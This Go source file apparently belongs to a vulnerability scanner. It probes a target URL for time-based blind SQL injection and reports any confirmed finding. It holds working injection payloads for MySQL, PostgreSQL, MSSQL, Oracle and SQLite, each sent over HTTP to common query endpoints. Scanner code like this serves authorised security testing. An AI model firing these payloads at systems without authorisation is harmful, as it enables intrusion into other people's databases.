package sqliengine

import (
	"DORM/models"
	"fmt"
	"net/http"
	"net/url"
	"time"
)

// ============================================================
//  TIME-BASED BLIND SQL INJECTION
//  SLEEP · pg_sleep · WAITFOR · BENCHMARK · Adaptive Threshold
// ============================================================

// RunTimeBasedBlind tests for time-based blind SQL injection.
func RunTimeBasedBlind(client *http.Client, baseURL string, target models.ScanTarget) *models.Vulnerability {
	client = models.Unqueued(client)
	sleepSeconds := 5

	sleep := time.Duration(sleepSeconds) * time.Second

	// Baseline: the slowest of three clean requests, all of which must be
	// answered. A slow or unreachable endpoint cannot show a sleep: the
	// scan client gives up after 10 s, and a request it gave up on used to
	// count as a delay.
	baseLatency, ok := slowestAnswer(client, baseURL+"/?id=1", 3)
	if !ok || baseLatency+sleep > 9*time.Second {
		return nil
	}
	threshold := sleep + baseLatency - 500*time.Millisecond

	timePayloads := map[string]string{
		"MySQL/MariaDB":       fmt.Sprintf("' AND SLEEP(%d)--", sleepSeconds),
		"MySQL (BENCHMARK)":   "' AND BENCHMARK(10000000,SHA1('dorm'))--",
		"PostgreSQL":          fmt.Sprintf("'; SELECT pg_sleep(%d)--", sleepSeconds),
		"PostgreSQL (inline)": fmt.Sprintf("' AND (SELECT pg_sleep(%d))::text='1", sleepSeconds),
		"MSSQL":               fmt.Sprintf("'; WAITFOR DELAY '00:00:%02d'--", sleepSeconds),
		"MSSQL (stacked)":     fmt.Sprintf("' WAITFOR DELAY '00:00:%02d'--", sleepSeconds),
		"Oracle":              fmt.Sprintf("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('dorm',%d)--", sleepSeconds),
		"SQLite":              "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000))))--",
	}

	// Test on multiple endpoints
	testEndpoints := []string{"/?id=", "/?cat=", "/?item=", "/?user=", "/search?q=", "/view?id="}

	for _, ep := range testEndpoints {
		for dbType, payload := range timePayloads {
			targetURL := baseURL + ep + url.QueryEscape(payload)
			duration, answered := timedGet(client, targetURL)
			if !answered || duration < threshold {
				continue
			}
			// One slow answer is not proof. The same payload must be slow
			// again, and the same endpoint with a plain value must not be.
			again, answered := timedGet(client, targetURL)
			if !answered || again < threshold {
				continue
			}
			control, answered := timedGet(client, baseURL+ep+"1")
			if !answered || control > baseLatency+time.Second {
				continue
			}

			return &models.Vulnerability{
				Target:   target,
				Name:     fmt.Sprintf("Blind SQL Injection (Time-Based — %s)", dbType),
				Severity: "CRITICAL",
				CVSS:     9.9,
				Description: fmt.Sprintf(
					"Server response delayed by %.2f seconds — Time-Based Blind SQLi confirmed.\n"+
						"DB Type: %s\nPayload: %s\n"+
						"Baseline Latency: %.2fs\nAttack Latency: %.2fs (repeated: %.2fs)\n"+
						"Control (plain value): %.2fs\nAdaptive Threshold: %.2fs",
					duration.Seconds(), dbType, payload,
					baseLatency.Seconds(), duration.Seconds(), again.Seconds(), control.Seconds(), threshold.Seconds(),
				),
				Solution:  "Validate inputs and use Prepared Statements.",
				Reference: "OWASP Blind SQL Injection",
			}
		}
	}

	return nil
}

// timedGet sends one GET and reports how long it took, and false when it
// got no answer: a timeout is the client giving up, not the database
// sleeping.
func timedGet(client *http.Client, u string) (time.Duration, bool) {
	start := time.Now()
	resp, err := client.Get(u)
	elapsed := time.Since(start)
	if err != nil || resp == nil {
		return elapsed, false
	}
	_ = resp.Body.Close()
	return elapsed, true
}

// slowestAnswer is the slowest of n answered GETs to u; false unless all n
// were answered.
func slowestAnswer(client *http.Client, u string, n int) (time.Duration, bool) {
	var slowest time.Duration
	for i := 0; i < n; i++ {
		d, ok := timedGet(client, u)
		if !ok {
			return 0, false
		}
		if d > slowest {
			slowest = d
		}
	}
	return slowest, true
}
